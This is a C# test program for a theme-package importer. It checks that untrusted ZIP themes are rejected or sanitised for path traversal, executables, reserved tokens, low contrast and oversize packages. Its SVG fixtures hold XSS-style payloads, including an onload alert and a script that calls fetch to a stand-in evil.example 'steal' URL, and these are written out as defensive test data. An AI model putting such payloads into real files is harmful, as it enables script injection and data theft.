using System.IO.Compression;
using System.Text;
using MyAiAssistant.Services.ThemePack;

namespace ThemePack.Tests;

/// <summary>
/// Pins the import rules for theme packages. Everything here is a refusal we must be able to make
/// before a single byte of an untrusted ZIP reaches the theme folder: path escapes, executables,
/// schema drift, oversized packages, unsanitised SVG, unreadable contrast and unknowable fallbacks.
///
/// The package is also required to be read-only input — a rejected file stays on disk exactly as it
/// was, so the user can look at it and we can explain what was wrong.
/// </summary>
internal static class Program
{
    private const string BaseColors =
        "\"background\": \"#101014\", \"text\": \"#F2F2F5\", \"textMuted\": \"#A0A0AA\", " +
        "\"border\": \"#6E6E7A\", \"accent\": \"#5AC8FA\"";

    private const string GoodSvg =
        "<svg xmlns=\"http://www.w3.org/2000/svg\" viewBox=\"0 0 24 24\">" +
        "<path d=\"M2 12L22 2 12 22 9 13z\" fill=\"#5AC8FA\"/></svg>";

    private static int _checks;

    private static int Main()
    {
        try
        {
            PackageStructureChecks();
            ManifestCompatibilityChecks();
            AssetAndSvgChecks();
            AccessibilityChecks();
            SizeLimitChecks();
            RejectedFileSurvivesChecks();

            Console.WriteLine($"All {_checks} theme-package checks passed.");
            return 0;
        }
        catch (Exception ex)
        {
            Console.Error.WriteLine("FAILED: " + ex.Message);
            return 1;
        }
    }

    private static void PackageStructureChecks()
    {
        var ok = Validate(Files(ManifestJson()));
        Check(ok.IsValid, $"baseline package should import ({ok})");
        CheckEqual(0, ok.Issues.Count, "baseline package should raise no issues at all");
        CheckEqual("midnight-ink", ok.Manifest?.Id, "manifest id");
        CheckEqual(3, ok.EntryCount, "entry count");
        Check(ok.SanitizedAssets.ContainsKey("glyphs/send.svg"), "glyph SVG should be sanitised and available");

        var traversal = Files(ManifestJson());
        traversal["../evil.png"] = "x";
        CheckHasError(Validate(traversal), "theme.zip.unsafe-path", "parent-directory escape");

        var nested = Files(ManifestJson());
        nested["assets/../../evil.png"] = "x";
        CheckHasError(Validate(nested), "theme.zip.unsafe-path", "nested escape");

        var absolute = Files(ManifestJson());
        absolute["/etc/passwd"] = "x";
        CheckHasError(Validate(absolute), "theme.zip.unsafe-path", "absolute path");

        var backslash = Files(ManifestJson());
        backslash["assets\\wall.png"] = "x";
        CheckHasError(Validate(backslash), "theme.zip.unsafe-path", "backslash path");

        var device = Files(ManifestJson());
        device["CON.png"] = "x";
        CheckHasError(Validate(device), "theme.zip.unsafe-path", "windows device name");

        var executable = Files(ManifestJson());
        executable["assets/payload.exe"] = "MZ";
        CheckHasError(Validate(executable), "theme.zip.forbidden-type", "executable entry");

        var script = Files(ManifestJson());
        script["assets/behaviour.js"] = "alert(1)";
        CheckHasError(Validate(script), "theme.zip.forbidden-type", "script entry");

        var duplicate = Files(ManifestJson());
        duplicate["assets/Wall.png"] = "dupe";
        CheckHasError(Validate(duplicate), "theme.zip.duplicate-entry", "duplicate entry");

        var noManifest = Files(ManifestJson());
        noManifest.Remove("theme.json");
        CheckHasError(Validate(noManifest), "theme.manifest.missing", "missing manifest");

        var brokenJson = Files("{ \"schemaVersion\": 1, ");
        CheckHasError(Validate(brokenJson), "theme.manifest.invalid-json", "broken manifest json");
    }

    private static void ManifestCompatibilityChecks()
    {
        var tooNew = Validate(Files(ManifestJson(schemaVersion: 2)));
        CheckHasError(tooNew, "theme.manifest.too-new", "schema from the future");

        var noVersion = Validate(Files(ManifestJson(schemaVersion: 0)));
        CheckHasError(noVersion, "theme.manifest.no-schema-version", "missing schema version");

        CheckHasError(Validate(Files(ManifestJson(id: "Midnight_Ink"))), "theme.manifest.bad-id", "uppercase id");
        CheckHasError(Validate(Files(ManifestJson(id: "x"))), "theme.manifest.bad-id", "one-character id");
        CheckHasError(Validate(Files(ManifestJson(name: ""))), "theme.manifest.no-name", "missing name");

        // A package written for a newer build must still load here: unknown members are ignored.
        var unknown = Validate(Files(ManifestJson(
            extraRoot: ", \"futureSection\": { \"a\": 1 }",
            extraTokens: ", \"futureToken\": { \"b\": [1, 2, 3] }")));
        Check(unknown.IsValid, $"unknown fields must be ignored, not rejected ({unknown})");
        CheckEqual(0, unknown.Issues.Count, "unknown fields should not even warn");

        var reserved = Validate(Files(ManifestJson(
            colors: BaseColors + ", \"safety.confirm\": \"#FF0000\"")));
        CheckHasError(reserved, "theme.tokens.reserved", "theme may not override safety text tokens");

        var badColor = Validate(Files(ManifestJson(
            colors: BaseColors + ", \"accent2\": \"blue\"")));
        CheckHasError(badColor, "theme.tokens.bad-color", "colour token that is not a colour");
    }

    private static void AssetAndSvgChecks()
    {
        var missing = Validate(Files(ManifestJson(
            assets: "\"wallpaper\": { \"type\": \"image\", \"path\": \"assets/nope.png\" }")));
        CheckHasError(missing, "theme.assets.missing", "declared asset that is not in the zip");

        var mismatch = Validate(Files(ManifestJson(
            assets: "\"wallpaper\": { \"type\": \"svg\", \"path\": \"assets/wall.png\" }")));
        CheckHasError(mismatch, "theme.assets.type-mismatch", "asset type that does not match its file");

        var badType = Validate(Files(ManifestJson(
            assets: "\"wallpaper\": { \"type\": \"video\", \"path\": \"assets/wall.png\" }")));
        CheckHasError(badType, "theme.assets.bad-type", "unsupported asset type");

        // Strippable content: removed, but the drawing survives and the package still imports.
        var hostile = Files(ManifestJson());
        hostile["glyphs/send.svg"] =
            "<svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert(1)\" viewBox=\"0 0 24 24\">" +
            "<style>path{fill:red}</style>" +
            "<script>fetch('https://evil.example/steal')</script>" +
            "<foreignObject><div>x</div></foreignObject>" +
            "<animate attributeName=\"x\" to=\"9\"/>" +
            "<rect x=\"0\" y=\"0\" width=\"4\" height=\"4\" fill=\"#fff\" style=\"fill:blue\"/>" +
            "<path d=\"M2 12L22 2 12 22z\" fill=\"#5AC8FA\"/></svg>";
        var sanitizedResult = Validate(hostile);
        Check(sanitizedResult.IsValid, $"strippable SVG content should import after cleaning ({sanitizedResult})");
        var clean = sanitizedResult.SanitizedAssets["glyphs/send.svg"];
        foreach (var banned in new[] { "script", "onload", "animate", "foreignObject", "<style", "evil" })
            Check(!clean.Contains(banned, StringComparison.OrdinalIgnoreCase), $"sanitised svg still contains '{banned}'");
        Check(clean.Contains("<path"), "sanitised svg lost its actual drawing");
        Check(sanitizedResult.Issues.Any(i => i.Code == "theme.svg.stripped"), "stripped content should be reported");

        // Not safely strippable: an off-package reference is refused instead of patched.
        var external = Files(ManifestJson());
        external["glyphs/send.svg"] =
            "<svg xmlns=\"http://www.w3.org/2000/svg\"><use href=\"https://evil.example/x.svg\"/>" +
            "<path d=\"M0 0h4v4z\"/></svg>";
        var externalResult = Validate(external);
        CheckHasError(externalResult, "theme.svg.rejected", "off-package reference");
        Check(externalResult.Issues.Any(i => i.Message.Contains("包外资源")),
            "rejection reason should name the off-package reference");

        var doctype = Files(ManifestJson());
        doctype["glyphs/send.svg"] =
            "<?xml version=\"1.0\"?><!DOCTYPE svg [<!ENTITY x \"y\">]>" +
            "<svg xmlns=\"http://www.w3.org/2000/svg\"><path d=\"M0 0h4v4z\"/></svg>";
        CheckHasError(Validate(doctype), "theme.svg.rejected", "DOCTYPE / entity declaration");

        var wrongRoot = Files(ManifestJson());
        wrongRoot["glyphs/send.svg"] = "<html><body>not a glyph</body></html>";
        CheckHasError(Validate(wrongRoot), "theme.svg.rejected", "non-svg root element");

        var emptyDrawing = Files(ManifestJson());
        emptyDrawing["glyphs/send.svg"] = "<svg xmlns=\"http://www.w3.org/2000/svg\"><title>t</title></svg>";
        CheckHasError(Validate(emptyDrawing), "theme.svg.rejected", "svg with nothing to draw");
    }

    private static void AccessibilityChecks()
    {
        var darkText = Validate(Files(ManifestJson(colors: "\"background\": \"#FFFFFF\", \"text\": \"#999999\"")));
        CheckHasError(darkText, "theme.contrast.too-low", "grey-on-white body text");

        var goodContrast = Validate(Files(ManifestJson(colors: "\"background\": \"#FFFFFF\", \"text\": \"#767676\"")));
        Check(goodContrast.IsValid, $"4.54:1 body text should pass ({goodContrast})");
        var ratio = ThemeAccessibility.Contrast("#FFFFFF", "#767676");
        Check(ratio is > 4.5 and < 4.6, $"expected the known 4.54:1 ratio, measured {ratio:0.000}");

        var missingBackground = Validate(Files(ManifestJson(colors: "\"text\": \"#FFFFFF\"")));
        CheckHasError(missingBackground, "theme.contrast.no-background", "no background token");

        var tinyTargets = Validate(Files(ManifestJson(hitTargetDips: 12)));
        CheckHasError(tinyTargets, "theme.hit-target.too-small", "hit target below the WCAG minimum");

        var undeclaredMotion = Validate(Files(ManifestJson(reducedMotion: false)));
        Check(undeclaredMotion.IsValid, "reducedMotion=false is a warning, not a refusal");
        Check(undeclaredMotion.Issues.Any(i => i.Code == "theme.motion.undeclared" && i.Severity == ThemeIssueSeverity.Warning),
            "reducedMotion=false should still warn");
    }

    private static void SizeLimitChecks()
    {
        const long GiB = 1L << 30;
        const long MiB = 1L << 20;

        CheckEqual(1L * GiB, ThemePackageValidator.ResolveLimit(new ThemeValidationContext { DeviceFreeBytes = 2 * GiB }).LimitBytes,
            "2 GB free -> 1 GB cap");
        CheckEqual(128L * MiB, ThemePackageValidator.ResolveLimit(new ThemeValidationContext { DeviceFreeBytes = 300 * MiB }).LimitBytes,
            "300 MB free -> 128 MB cap");
        CheckEqual(1L * GiB, ThemePackageValidator.ResolveLimit(new ThemeValidationContext { DeviceFreeBytes = 0 }).LimitBytes,
            "unknown free space -> absolute ceiling");
        CheckEqual(1L * GiB, ThemePackageValidator.ResolveLimit(new ThemeValidationContext { DeviceFreeBytes = 100 * GiB }).LimitBytes,
            "a huge disk still caps at 1 GB");
        CheckEqual(1L * GiB, ThemePackageValidator.ResolveLimit(new ThemeValidationContext { OverrideLimitBytes = 8 * GiB }).LimitBytes,
            "override cannot exceed 1 GB");
        CheckEqual(64L * MiB, ThemePackageValidator.ResolveLimit(new ThemeValidationContext { OverrideLimitBytes = 1 * MiB }).LimitBytes,
            "override cannot go below the floor");

        foreach (var free in new long[] { 0, 300 * MiB, 100 * GiB })
        {
            var reason = ThemePackageValidator.ResolveLimit(new ThemeValidationContext { DeviceFreeBytes = free }).Reason;
            Check(!string.IsNullOrWhiteSpace(reason), $"limit reason must be explainable (free={free}): '{reason}'");
        }

        // 65 MiB of zeros against the 64 MiB floor: over the cap, and cheap to build.
        var bytes = BuildOversizedPackage(65);
        var over = ThemePackageValidator.Validate(new MemoryStream(bytes),
            new ThemeValidationContext { OverrideLimitBytes = ThemePackageValidator.FloorLimitBytes });
        CheckHasError(over, "theme.zip.too-large", "package over the resolved cap");
        Check(over.TotalUncompressedBytes > ThemePackageValidator.FloorLimitBytes,
            "oversize report should carry the measured size");
    }

    private static void RejectedFileSurvivesChecks()
    {
        var path = Path.Combine(Path.GetTempPath(), $"theme-reject-{Guid.NewGuid():N}.zip");
        var truncated = Package(Files(ManifestJson()));
        File.WriteAllBytes(path, truncated[..(truncated.Length / 2)]);
        var lengthBefore = new FileInfo(path).Length;

        try
        {
            var result = ThemePackageValidator.ValidateFile(path, new ThemeValidationContext { DeviceFreeBytes = 8L << 30 });
            Check(!result.IsValid, "truncated zip must be rejected");
            CheckHasError(result, "theme.zip.invalid", "truncated zip");
            Check(File.Exists(path), "a rejected package must not be deleted");
            CheckEqual(lengthBefore, new FileInfo(path).Length, "a rejected package must not be modified");

            CheckEqual("default", result.FallbackThemeId, "rejected package falls back to the built-in theme");
            Check(Validate(Files(ManifestJson())).FallbackThemeId is null, "an accepted package has no fallback");
        }
        finally
        {
            File.Delete(path);
        }

        var missing = ThemePackageValidator.ValidateFile(Path.Combine(Path.GetTempPath(), "no-such-theme.zip"),
            new ThemeValidationContext());
        CheckHasError(missing, "theme.package.missing", "missing package path");
    }

    private static string ManifestJson(
        int schemaVersion = 1,
        string id = "midnight-ink",
        string name = "Midnight Ink",
        string colors = BaseColors,
        double hitTargetDips = 40,
        bool reducedMotion = true,
        string assets = "\"wallpaper\": { \"type\": \"image\", \"path\": \"assets/wall.png\" }",
        string extraRoot = "",
        string extraTokens = "")
    {
        var versionLine = schemaVersion > 0 ? $"\"schemaVersion\": {schemaVersion}," : "";
        return $$"""
        {
          {{versionLine}}
          "id": "{{id}}",
          "name": "{{name}}",
          "author": "tests",
          "tokens": {
            "colors": { {{colors}} },
            "radii": { "card": 12 },
            "glyphs": { "send": "glyphs/send.svg" },
            "hitTargetDips": {{hitTargetDips}},
            "reducedMotion": {{(reducedMotion ? "true" : "false")}}{{extraTokens}}
          },
          "assets": { {{assets}} }{{extraRoot}}
        }
        """;
    }

    private static Dictionary<string, string> Files(string manifest) => new()
    {
        ["theme.json"] = manifest,
        ["assets/wall.png"] = "PNGDATA",
        ["glyphs/send.svg"] = GoodSvg,
    };

    private static ThemeValidationResult Validate(Dictionary<string, string> files) =>
        ThemePackageValidator.Validate(new MemoryStream(Package(files)),
            new ThemeValidationContext { DeviceFreeBytes = 8L << 30, MaxSupportedSchemaVersion = 1 });

    private static byte[] Package(Dictionary<string, string> files)
    {
        using var buffer = new MemoryStream();
        using (var zip = new ZipArchive(buffer, ZipArchiveMode.Create, leaveOpen: true))
        {
            foreach (var (name, content) in files)
            {
                var entry = zip.CreateEntry(name);
                using var stream = entry.Open();
                var bytes = Encoding.UTF8.GetBytes(content);
                stream.Write(bytes, 0, bytes.Length);
            }
        }
        return buffer.ToArray();
    }

    private static byte[] BuildOversizedPackage(int megabytes)
    {
        using var buffer = new MemoryStream();
        using (var zip = new ZipArchive(buffer, ZipArchiveMode.Create, leaveOpen: true))
        {
            var manifest = zip.CreateEntry("theme.json");
            using (var stream = manifest.Open())
            {
                var bytes = Encoding.UTF8.GetBytes(ManifestJson());
                stream.Write(bytes, 0, bytes.Length);
            }

            var payload = zip.CreateEntry("assets/wall.png");
            using var big = payload.Open();
            var chunk = new byte[64 * 1024];
            for (var i = 0; i < megabytes * 16; i++) big.Write(chunk, 0, chunk.Length);
        }
        return buffer.ToArray();
    }

    private static void Check(bool condition, string name)
    {
        _checks++;
        if (!condition) throw new Exception(name);
    }

    private static void CheckEqual<T>(T expected, T actual, string name)
    {
        _checks++;
        if (!EqualityComparer<T>.Default.Equals(expected, actual))
            throw new Exception($"{name}: expected '{expected}', got '{actual}'");
    }

    private static void CheckHasError(ThemeValidationResult result, string code, string name)
    {
        _checks++;
        if (result.Issues.Exists(i => i.Code == code && i.Severity == ThemeIssueSeverity.Error)) return;
        throw new Exception($"{name}: expected error '{code}', got {result}");
    }
}
